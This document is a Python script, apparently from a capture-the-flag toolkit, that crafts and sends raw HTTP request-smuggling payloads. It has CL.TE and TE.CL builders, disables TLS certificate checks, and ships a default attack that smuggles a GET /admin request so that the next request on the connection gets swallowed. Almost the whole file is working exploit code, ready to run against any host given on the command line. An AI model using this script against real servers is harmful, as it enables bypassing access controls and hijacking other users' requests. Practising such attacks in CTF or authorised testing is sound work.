#!/usr/bin/env python3
"""Send exact bytes. For request smuggling, CRLF injection, malformed requests - anything
requests/curl would "fix" for you.

    python3 smuggle.py                         # prints the built requests (dry run)
    python3 smuggle.py target 80               # CL.TE probe + pipelined follow-up
    python3 smuggle.py target 443 tls

Edit the bottom of the file. Cheatsheet: ../01-cheatsheets/ctf-cheatsheets/web/request-smuggling.md
"""
import socket
import ssl
import sys


def send(host, port, raw, tls=False, timeout=5):
    s = socket.create_connection((host, port), timeout=timeout)
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["http/1.1"])
        s = ctx.wrap_socket(s, server_hostname=host)
    s.sendall(raw)
    out = b""
    try:
        while True:
            d = s.recv(65536)
            if not d:
                break
            out += d
    except socket.timeout:
        pass
    s.close()
    return out


def req(method, path, host, headers=(), body=b"", cl=True):
    """Build a request with real CRLFs. headers = iterable of raw 'Name: value' strings."""
    lines = [f"{method} {path} HTTP/1.1", f"Host: {host}", *headers]
    if cl:
        lines.append(f"Content-Length: {len(body)}")
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body


def chunked(data):
    """Encode one chunk + terminator."""
    return hex(len(data))[2:].encode() + b"\r\n" + data + b"\r\n0\r\n\r\n"


def cl_te(host, smuggled, path="/"):
    """Front uses Content-Length, back uses Transfer-Encoding."""
    body = b"0\r\n\r\n" + smuggled
    return req("POST", path, host, ["Transfer-Encoding: chunked"], body)


def te_cl(host, smuggled, path="/"):
    """Front uses Transfer-Encoding, back uses Content-Length."""
    body = chunked(smuggled)
    first_line_len = len(hex(len(smuggled))[2:]) + 2          # '<hex>\r\n'
    head = (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
            f"Content-Length: {first_line_len}\r\nTransfer-Encoding: chunked\r\n\r\n").encode()
    return head + body


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "TARGET"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    tls = len(sys.argv) > 3

    # The request the back-end should see as a separate one. The trailing body swallows the
    # first line of whatever request comes next on the connection.
    smuggled = req("GET", "/admin", "localhost",
                   ["Content-Type: application/x-www-form-urlencoded", "Content-Length: 10"], b"x=", cl=False)
    follow = req("GET", "/", host, cl=False)

    attack = cl_te(host, smuggled)
    # attack = te_cl(host, smuggled)

    if host == "TARGET":
        print(attack.decode().replace("\r", "\\r"))
        print("-----\n" + te_cl(host, smuggled).decode().replace("\r", "\\r"))
    else:
        print(send(host, port, attack + follow, tls).decode(errors="replace"))
